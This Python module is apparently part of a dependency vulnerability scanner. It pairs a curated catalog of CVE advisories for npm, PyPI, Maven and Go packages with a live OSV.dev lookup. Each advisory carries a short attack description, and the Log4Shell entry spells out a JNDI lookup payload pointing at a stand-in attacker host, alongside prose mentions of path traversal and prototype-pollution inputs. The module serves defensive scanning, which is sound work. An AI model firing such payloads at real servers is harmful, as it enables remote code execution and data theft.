"""Curated CVE vulnerability database with optional live OSV.dev enrichment."""

from __future__ import annotations

import json
import re
import urllib.error
import urllib.request
from typing import Any

# Built-in CVE catalog covering npm, PyPI, Maven, and Go packages.
# Each entry: ecosystem -> lowercase package -> list of CVE advisories.
BUILTIN_CVES: dict[str, dict[str, list[dict[str, Any]]]] = {
    "npm": {
        "lodash": [
            {
                "cve_id": "CVE-2021-23337",
                "severity": "HIGH",
                "cvss": 7.2,
                "lt": "4.17.21",
                "fixed": "4.17.21",
                "title": "Command Injection in lodash template",
                "description": "lodash versions prior to 4.17.21 are vulnerable to Command Injection via the template function.",
                "exploit": "An attacker supplying crafted template variable options can execute arbitrary OS commands on the Node.js server.",
                "cwe": "CWE-77",
            },
            {
                "cve_id": "CVE-2020-8203",
                "severity": "HIGH",
                "cvss": 7.4,
                "lt": "4.17.19",
                "fixed": "4.17.21",
                "title": "Prototype Pollution in lodash zipObjectDeep",
                "description": "Prototype pollution allows attackers to inject properties into Object.prototype.",
                "exploit": "Attackers bypass authentication flags or trigger denial of service across shared Node.js request handlers.",
                "cwe": "CWE-1321",
            },
        ],
        "express": [
            {
                "cve_id": "CVE-2024-29041",
                "severity": "MEDIUM",
                "cvss": 6.1,
                "lt": "4.19.2",
                "fixed": "4.19.2",
                "title": "Open Redirect in express res.location / res.redirect",
                "description": "Malformed URLs passed to res.redirect() in Express < 4.19.2 can redirect users to untrusted external domains.",
                "exploit": "Phishing links abuse your trusted domain to bounce victims to attacker-controlled credential-harvesting sites.",
                "cwe": "CWE-601",
            },
            {
                "cve_id": "CVE-2022-24999",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "4.17.3",
                "fixed": "4.19.2",
                "title": "qs Prototype Pollution via Express query parser",
                "description": "Express bundles vulnerable qs versions prior to 4.17.3 allowing crafted query strings to pollute prototypes.",
                "exploit": "Unauthenticated HTTP GET requests with __proto__ payloads crash Node workers or alter app logic.",
                "cwe": "CWE-1321",
            },
        ],
        "axios": [
            {
                "cve_id": "CVE-2023-45857",
                "severity": "MEDIUM",
                "cvss": 6.5,
                "lt": "1.6.0",
                "fixed": "1.7.4",
                "title": "Axios XSRF-TOKEN Header Leakage to Third-Party Hosts",
                "description": "Axios < 1.6.0 inadvertently includes confidential X-XSRF-TOKEN cookies/headers on cross-site requests.",
                "exploit": "Third-party webhooks or redirects capture sensitive CSRF tokens from backend or browser API calls.",
                "cwe": "CWE-352",
            },
            {
                "cve_id": "CVE-2021-3749",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "0.21.2",
                "fixed": "1.7.4",
                "title": "Regular Expression Denial of Service (ReDoS) in axios",
                "description": "Axios < 0.21.2 trim function exhibits catastrophic backtracking on long whitespace strings.",
                "exploit": "Attackers send large crafted payloads that freeze the Node.js event loop and knock the API offline.",
                "cwe": "CWE-1333",
            },
        ],
        "jsonwebtoken": [
            {
                "cve_id": "CVE-2022-23529",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "lt": "9.0.0",
                "fixed": "9.0.2",
                "title": "Insecure Key Retrieval / RCE Risk in jsonwebtoken",
                "description": "jsonwebtoken < 9.0.0 allows malicious secretOrPublicKey objects to trigger arbitrary code execution or signature bypass.",
                "exploit": "If key retrieval accepts user-influenced metadata, attackers forge valid admin JWTs or execute code.",
                "cwe": "CWE-287",
            },
        ],
        "minimist": [
            {
                "cve_id": "CVE-2021-44906",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "lt": "1.2.6",
                "fixed": "1.2.8",
                "title": "Prototype Pollution in minimist",
                "description": "minimist <= 1.2.5 is vulnerable to Prototype Pollution via --__proto__ CLI/argument parsing.",
                "exploit": "Attackers inject properties like env/shell into child_process gadgets, escalating to Remote Code Execution.",
                "cwe": "CWE-1321",
            },
        ],
        "node-fetch": [
            {
                "cve_id": "CVE-2022-0235",
                "severity": "HIGH",
                "cvss": 8.8,
                "lt": "2.6.7",
                "fixed": "2.6.7",
                "title": "Exposure of Sensitive Information on Redirects in node-fetch",
                "description": "node-fetch < 2.6.7 forwards Authorization and Cookie headers across cross-origin redirects.",
                "exploit": "An attacker-controlled redirect target steals internal bearer tokens and session cookies.",
                "cwe": "CWE-200",
            },
        ],
        "tar": [
            {
                "cve_id": "CVE-2021-37713",
                "severity": "HIGH",
                "cvss": 8.6,
                "lt": "6.1.9",
                "fixed": "6.2.1",
                "title": "Arbitrary File Overwrite via Symlink in node-tar",
                "description": "node-tar < 6.1.9 fails to sanitize symlinks during archive extraction.",
                "exploit": "Uploading a malicious .tar archive overwrites files outside the extraction directory (e.g., .ssh/authorized_keys or app code).",
                "cwe": "CWE-22",
            },
        ],
        "semver": [
            {
                "cve_id": "CVE-2022-25883",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "7.5.2",
                "fixed": "7.5.4",
                "title": "Regular Expression Denial of Service in semver",
                "description": "semver < 7.5.2 suffers from ReDoS when parsing untrusted version range strings.",
                "exploit": "Submitting crafted version strings stalls API threads and exhausts CPU.",
                "cwe": "CWE-1333",
            },
        ],
        "ws": [
            {
                "cve_id": "CVE-2024-37890",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "8.17.1",
                "fixed": "8.17.1",
                "title": "Denial of Service in ws via HTTP Upgrade Headers",
                "description": "ws < 8.17.1 crashes the Node process when handling requests with too many HTTP headers.",
                "exploit": "A single unauthenticated WebSocket handshake with excess headers crashes the entire backend server.",
                "cwe": "CWE-476",
            },
        ],
    },
    "PyPI": {
        "requests": [
            {
                "cve_id": "CVE-2023-32681",
                "severity": "MEDIUM",
                "cvss": 6.1,
                "lt": "2.31.0",
                "fixed": "2.32.3",
                "title": "Proxy-Authorization Header Leak in requests",
                "description": "requests < 2.31.0 leaks Proxy-Authorization headers to destination servers on HTTPS redirects.",
                "exploit": "Outbound service calls redirected externally expose corporate proxy credentials.",
                "cwe": "CWE-200",
            },
        ],
        "urllib3": [
            {
                "cve_id": "CVE-2023-45803",
                "severity": "MEDIUM",
                "cvss": 5.9,
                "lt": "2.0.7",
                "fixed": "2.2.2",
                "title": "Request Body Not Stripped on HTTP 303/302 Redirects",
                "description": "urllib3 < 2.0.7 retains sensitive POST bodies and Cookie headers after certain redirects.",
                "exploit": "Sensitive payloads intended for an internal endpoint leak to redirected external hosts.",
                "cwe": "CWE-200",
            },
            {
                "cve_id": "CVE-2021-33503",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "1.26.5",
                "fixed": "2.2.2",
                "title": "ReDoS in urllib3 URL Authority Parser",
                "description": "Crafted URLs with many '@' characters cause catastrophic regex backtracking in urllib3.",
                "exploit": "User-provided webhook URLs hang worker processes indefinitely.",
                "cwe": "CWE-1333",
            },
        ],
        "pyyaml": [
            {
                "cve_id": "CVE-2020-14343",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "lt": "5.4",
                "fixed": "6.0.2",
                "title": "Arbitrary Code Execution in PyYAML full_load / load",
                "description": "PyYAML < 5.4 allows arbitrary Python object instantiation via !!python/object tags.",
                "exploit": "Parsing untrusted YAML config or API payloads immediately executes arbitrary shell commands on the server.",
                "cwe": "CWE-502",
            },
        ],
        "flask": [
            {
                "cve_id": "CVE-2023-30861",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "2.3.2",
                "fixed": "3.0.3",
                "title": "Session Cookie Disclosure via Vary: Cookie Misconfiguration",
                "description": "Flask < 2.3.2 may allow caching proxies to store and serve another user's session cookie.",
                "exploit": "CDN or reverse-proxy caches leak authenticated session tokens across concurrent users.",
                "cwe": "CWE-539",
            },
        ],
        "django": [
            {
                "cve_id": "CVE-2024-42005",
                "severity": "CRITICAL",
                "cvss": 9.8,
                "lt": "4.2.15",
                "fixed": "5.0.8",
                "title": "SQL Injection in Django QuerySet.values() / values_list()",
                "description": "Django versions prior to 4.2.15 are vulnerable to SQL injection when passing crafted JSONField aliases.",
                "exploit": "Attackers extract database tables or dump user password hashes via crafted API filter keys.",
                "cwe": "CWE-89",
            },
        ],
        "jinja2": [
            {
                "cve_id": "CVE-2024-34064",
                "severity": "MEDIUM",
                "cvss": 6.1,
                "lt": "3.1.4",
                "fixed": "3.1.4",
                "title": "XSS via xmlattr Filter in Jinja2",
                "description": "Jinja2 < 3.1.4 accepts keys with spaces/slashes in xmlattr, permitting HTML attribute injection.",
                "exploit": "Attackers inject onclick/onerror handlers into rendered HTML templates and hijack user sessions.",
                "cwe": "CWE-79",
            },
        ],
        "pillow": [
            {
                "cve_id": "CVE-2023-50447",
                "severity": "CRITICAL",
                "cvss": 8.1,
                "lt": "10.2.0",
                "fixed": "10.4.0",
                "title": "Arbitrary Code Execution via Pillow ImageMath.eval",
                "description": "Pillow < 10.2.0 allows arbitrary expression evaluation through crafted environment keys in ImageMath.eval.",
                "exploit": "Image processing pipelines accepting dynamic expressions execute arbitrary Python code.",
                "cwe": "CWE-94",
            },
        ],
        "cryptography": [
            {
                "cve_id": "CVE-2024-26130",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "42.0.4",
                "fixed": "43.0.1",
                "title": "NULL Pointer Dereference in PKCS12 Parsing",
                "description": "cryptography < 42.0.4 crashes when loading malformed PKCS#12 certificates.",
                "exploit": "Uploading a malformed client certificate triggers an immediate service crash.",
                "cwe": "CWE-476",
            },
        ],
        "werkzeug": [
            {
                "cve_id": "CVE-2024-34069",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "3.0.3",
                "fixed": "3.0.4",
                "title": "Remote Code Execution via Werkzeug Debugger PIN Bypass",
                "description": "Werkzeug < 3.0.3 debugger allows cross-origin execution if exposed or combined with misconfigured Host headers.",
                "exploit": "Exposed dev/staging servers with Werkzeug debugger grant attackers an interactive Python shell.",
                "cwe": "CWE-94",
            },
        ],
        "aiohttp": [
            {
                "cve_id": "CVE-2024-23334",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "3.9.2",
                "fixed": "3.10.5",
                "title": "Path Traversal in aiohttp Static File Serving",
                "description": "aiohttp < 3.9.2 with follow_symlinks enabled permits directory traversal outside static roots.",
                "exploit": "Attackers read /etc/passwd or .env files using crafted ../../ HTTP paths.",
                "cwe": "CWE-22",
            },
        ],
    },
    "Maven": {
        "org.apache.logging.log4j:log4j-core": [
            {
                "cve_id": "CVE-2021-44228",
                "severity": "CRITICAL",
                "cvss": 10.0,
                "lt": "2.17.1",
                "fixed": "2.23.1",
                "title": "Log4Shell Remote Code Execution in log4j-core",
                "description": "Log4j2 < 2.17.1 evaluates JNDI lookups inside logged user strings (e.g., User-Agent headers).",
                "exploit": "Sending `${jndi:ldap://attacker/exp}` in any logged HTTP header gives immediate RCE.",
                "cwe": "CWE-917",
            },
        ],
        "org.springframework:spring-web": [
            {
                "cve_id": "CVE-2024-22243",
                "severity": "HIGH",
                "cvss": 8.1,
                "lt": "6.1.4",
                "fixed": "6.1.12",
                "title": "Open Redirect & SSRF via UriComponentsBuilder",
                "description": "Spring Web < 6.1.4 misparses userinfo segments in URLs.",
                "exploit": "Attackers bypass host allowlists to trigger SSRF against internal cloud metadata endpoints.",
                "cwe": "CWE-918",
            },
        ],
    },
    "Go": {
        "golang.org/x/net": [
            {
                "cve_id": "CVE-2023-44487",
                "severity": "HIGH",
                "cvss": 7.5,
                "lt": "0.17.0",
                "fixed": "0.28.0",
                "title": "HTTP/2 Rapid Reset Denial of Service",
                "description": "golang.org/x/net < 0.17.0 is vulnerable to HTTP/2 stream cancellation floods.",
                "exploit": "Attackers exhaust server goroutines and CPU with zero-cost HTTP/2 RST_STREAM bursts.",
                "cwe": "CWE-400",
            },
        ],
    },
}


def parse_semver_tuple(version_str: str) -> tuple[int, ...]:
    """Normalize a version string like '^4.17.15' or '==2.28.1' into an integer tuple."""
    cleaned = re.sub(r"^[^0-9]*", "", version_str.strip())
    parts = re.findall(r"\d+", cleaned)
    if not parts:
        return (0, 0, 0)
    nums = [int(p) for p in parts[:4]]
    while len(nums) < 3:
        nums.append(0)
    return tuple(nums)


def version_lt(ver_a: str, ver_b: str) -> bool:
    """Return True if ver_a is strictly less than ver_b."""
    if not ver_a or ver_a in ("*", "latest"):
        return False
    return parse_semver_tuple(ver_a) < parse_semver_tuple(ver_b)


def query_osv_live(packages: list[dict[str, str]], timeout: float = 3.0) -> dict[tuple[str, str], list[dict[str, Any]]]:
    """Best-effort live batch query against OSV.dev API. Never raises on offline/network errors."""
    if not packages:
        return {}

    queries = []
    index_map: list[tuple[str, str]] = []
    for pkg in packages[:40]:
        ver = pkg.get("version", "").lstrip("^~>=<!= ")
        if not ver or ver in ("*", "latest"):
            continue
        queries.append(
            {
                "version": ver,
                "package": {
                    "name": pkg["name"],
                    "ecosystem": pkg["ecosystem"],
                },
            }
        )
        index_map.append((pkg["ecosystem"], pkg["name"].lower()))

    if not queries:
        return {}

    req = urllib.request.Request(
        "https://api.osv.dev/v1/querybatch",
        data=json.dumps({"queries": queries}).encode("utf-8"),
        headers={"Content-Type": "application/json", "User-Agent": "SecureShip/2.0"},
        method="POST",
    )

    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            payload = json.loads(resp.read().decode("utf-8"))
    except (urllib.error.URLError, TimeoutError, OSError, ValueError):
        return {}

    results: dict[tuple[str, str], list[dict[str, Any]]] = {}
    for idx, res in enumerate(payload.get("results", [])):
        vulns = res.get("vulns") or []
        if vulns and idx < len(index_map):
            key = index_map[idx]
            parsed = []
            for v in vulns[:3]:
                parsed.append(
                    {
                        "cve_id": v.get("id", "OSV-ADVISORY"),
                        "modified": v.get("modified", ""),
                    }
                )
            results[key] = parsed
    return results
